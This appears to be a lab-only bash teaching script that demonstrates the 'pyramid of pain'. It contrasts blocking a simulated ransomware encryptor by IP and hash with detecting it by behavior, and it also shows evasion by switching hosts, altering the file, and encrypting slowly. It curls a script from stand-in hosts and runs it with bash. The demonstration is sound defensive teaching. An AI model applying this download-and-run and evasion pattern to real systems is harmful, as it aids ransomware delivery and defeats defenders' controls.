#!/usr/bin/env bash
# pyramid_demo.sh: LAB ONLY (run as root on a lab VM, after ./netlab.sh up).
# Compares blocking indicators (IP, hash) with detecting behavior, and shows what each costs the attacker.
set -uo pipefail
cd "$(dirname "$0")" || exit; L=/srv/examplevet/lab7/share; C="ip netns exec clinic"
step() { printf '\n== %s ==\n' "$*"; }
fetch() { $C curl -sS -m 3 -o "$2" -w "HTTP %{http_code}, %{size_download} bytes\n" "http://$1:8000/encryptor.sh"; }
$C nft delete table inet ioc 2>/dev/null; rm -rf dl; mkdir dl

step "1. Attacker downloads the encryptor from 198.51.100.10"
fetch 198.51.100.10 dl/enc.sh

step "2. Defender blocks the IP (IOC from yesterday's report)"
$C nft add table inet ioc
$C nft add chain inet ioc out '{ type filter hook output priority 0; }'
$C nft add rule inet ioc out ip daddr 198.51.100.10 counter drop
fetch 198.51.100.10 dl/enc.sh || echo "blocked (exit $?)"

step "3. Attacker moves to 198.51.100.11 (cost: one address)"
fetch 198.51.100.11 dl/enc.sh

step "4. Defender checks the hash against the blocklist"
./ioc_check.sh blocklist.txt dl/enc.sh

step "5. Attacker adds one comment line (cost: seconds)"
echo "# build 2" >> dl/enc.sh
./ioc_check.sh blocklist.txt dl/enc.sh

step "6. It runs. Behavior detection doesn't care about the IP or the hash"
./setup_lab7.sh >/dev/null; cp dl/enc.sh /tmp/enc.sh; bash /tmp/enc.sh "$L" ; rm -f /tmp/enc.sh
./detect_mass_change.sh "$L"

step "7. But behavior detection has costs too: a legitimate records migration"
./setup_lab7.sh >/dev/null
find "$L" -type f -exec sed -i 's/fictional/fictional, migrated/' {} +
./detect_mass_change.sh "$L"

step "8. And an attacker can adapt: slow, new extension, no note"
./setup_lab7.sh >/dev/null
./slow_variant.sh "$L" 15
./detect_mass_change.sh "$L"
echo "files left to encrypt: $(find "$L" -type f ! -name '*.lck' | wc -l) of 36  (at 15 per 5 min)"

$C nft delete table inet ioc
